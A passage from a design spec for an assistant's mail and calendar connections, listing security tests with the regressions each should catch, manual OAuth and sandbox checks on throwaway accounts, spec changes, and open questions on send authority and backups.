- `the_card_endpoint_refuses_another_person_and_a_closed_card` — drop the owner check.
- `a_pasted_key_is_not_stored_and_an_exact_held_secret_cannot_be_sent_as_text` — store first, check after.
- `a_telegram_message_with_a_key_is_stored_and_prompted_redacted` — redact only the prompt.

Resolution and authority:
- `a_skill_learned_in_jeffs_inbox_used_in_amandas_turn_reaches_only_her_connection_or_none` (skills §6) —
  resolve by label across the org.
- `an_agent_initiated_chain_with_no_person_at_the_root_gets_no_connection` — accept `Speaker` alone.
- `a_delegation_past_its_expiry_resolves_nothing` — compare expiry with `<=` the wrong way.
- `send_is_never_delegable_and_never_standing` — offer a `StandingKey` on send.
- `after_an_outside_read_a_send_card_cannot_be_allowed_for_the_turn` — ignore the taint flag.
- `a_recipient_only_seen_in_the_mail_is_marked_on_the_card` — compare against all turn text.
- `reconnect_with_a_different_google_account_is_refused` — skip the `sub` check.
- `oauth_callback_with_another_sessions_state_is_refused` — drop the session hash check.
- `adding_or_widening_without_step_up_is_refused` — remove the step-up filter from widen.
- `an_admin_sees_counts_and_status_but_no_address_or_last4` — serialise the full `Connection`.

Tokens:
- `two_turns_refreshing_at_once_make_one_refresh_call` — drop the advisory lock.
- `a_rotated_refresh_token_is_saved_before_the_access_token_is_used` — commit after use.
- `invalid_grant_sets_needs_reconnect_and_is_not_retried` — classify it as transient.
- `granted_scopes_not_requested_scopes_are_recorded` — store the requested list.
- `revoke_sends_the_token_in_the_body_not_the_query` — build the revoke URL with `?token=`.

Leaks:
- `every_tool_result_is_scrubbed_of_held_secrets` — scrub arguments only (today's code).
- `connection_secrets_failure_takes_the_unchecked_path` — return an empty list on failure.
- `a_provider_error_never_echoes_its_body_or_the_token` — rethrow the inner exception.
- `no_span_or_log_line_carries_an_account_address` — tag the connection span with `Account`.

Sandbox (C6):
- `a_credentialed_run_has_the_secret_in_env_not_argv_and_the_container_is_gone_after` — pass via argv; keep
  the container.
- `a_process_from_an_earlier_command_cannot_read_the_runs_environ` — run in the room's long-lived container.
- `a_credentialed_run_reaches_only_its_connection_hosts` — open the egress allowlist to package hosts.
- `a_shared_room_credentialed_run_cannot_write_the_workspace` — mount it read-write.
- `run_output_echoing_the_token_is_scrubbed` — scrub with the org list but not the minted set, with a
  value not yet in the cache.

### Live checks on APPSVR2 (throwaway accounts)

With a throwaway Google account and a self-made Google Cloud project, following the wizard as written:
1. The wizard's steps match today's console; note every mismatch.
2. In "Testing", confirm the refresh token dies at about 7 days and the day-8 notice fires.
3. Published unverified: the warning screen appears, consent completes, the refresh token survives past 7
   days.
4. Untick a scope at Google's consent: the page shows the gap.
5. Revoke at myaccount.google.com: status turns `needs-reconnect` within a day.
6. Gmail app password + IMAP on the same account; JMAP with a read-only Fastmail token if one is available.
7. A card on a phone (PWA): masked entry, file upload, Connect in the same tab, return to the chat.
8. With OTLP export pointed at a local collector: grep the exported spans and the container logs for the
   seeded value and the account address; expect none.

## 13. Changes to earlier specs

- **Deployment §5:** the backup set no longer carries the Data Protection key ring; it carries a `KekId`
  index; restore asks for recovery keys. The round-trip test reads a model key *with* the recovery key.
- **Deployment §6:** the KEK file is a new install secret outside the environment file; "the key ring is in
  every backup set" is replaced by §1 here; the wrapping option there becomes `IKeyWrap`.
- **Dev workspaces §6:** "Credentials inside a workspace" stays an anti-goal for dev workspaces;
  credentialed runs use one-shot containers, never the dev container, and depend on its transport for
  host-scoped egress.
- **Main design §8:** "stored encrypted in the core" is made concrete by §1–§2; "per call" for MCP servers
  means per turn at most (§7).

## Questions for Jeff

1. **Default lifetime on the card.** Recommendation: *For this reply*, with *For this chat* and *Save* one
   tap away. The alternative (*For this chat*) asks less often and keeps values longer.
2. **Sending without a card.** Recommendation: never in v1, including jobs; a job that would send drafts
   instead and tells the owner. The alternative is a standing rule for sends to the owner's own addresses
   only.
3. **Mail as built-in tools first, scripts later.** Recommendation: M3 mail and calendar ship as core tools
   (C2–C4); existing mail scripts run unchanged only at C6, after the dev-workspace egress transport, since a
   token in an unscoped network is the riskiest place it can be. This moves "one of Hermes's mail scripts
   runs unchanged" later.
4. **Backups without keys.** Recommendation: take the Data Protection ring out of the backup set (a restore
   signs everyone out) and back up the KEK only as the recovery key the operator stores. The alternative,
   an encrypted key file in the set, is convenient and is the thing a backup thief wants.
5. **Gmail's default path.** Recommendation: offer Google OAuth as recommended (scoped, calendar included)
   and an app password as the quick start (mail only, whole mailbox), side by side with the trade-off. The
   alternative is OAuth only, which is the painful setup this design is trying not to require.
6. **Room shares in v1.** Recommendation: yes, read-only, owner opt-in, shown in the room's settings, so a
   family calendar brief can post in a shared room. The alternative is to defer and have such briefs go to
   each person privately.
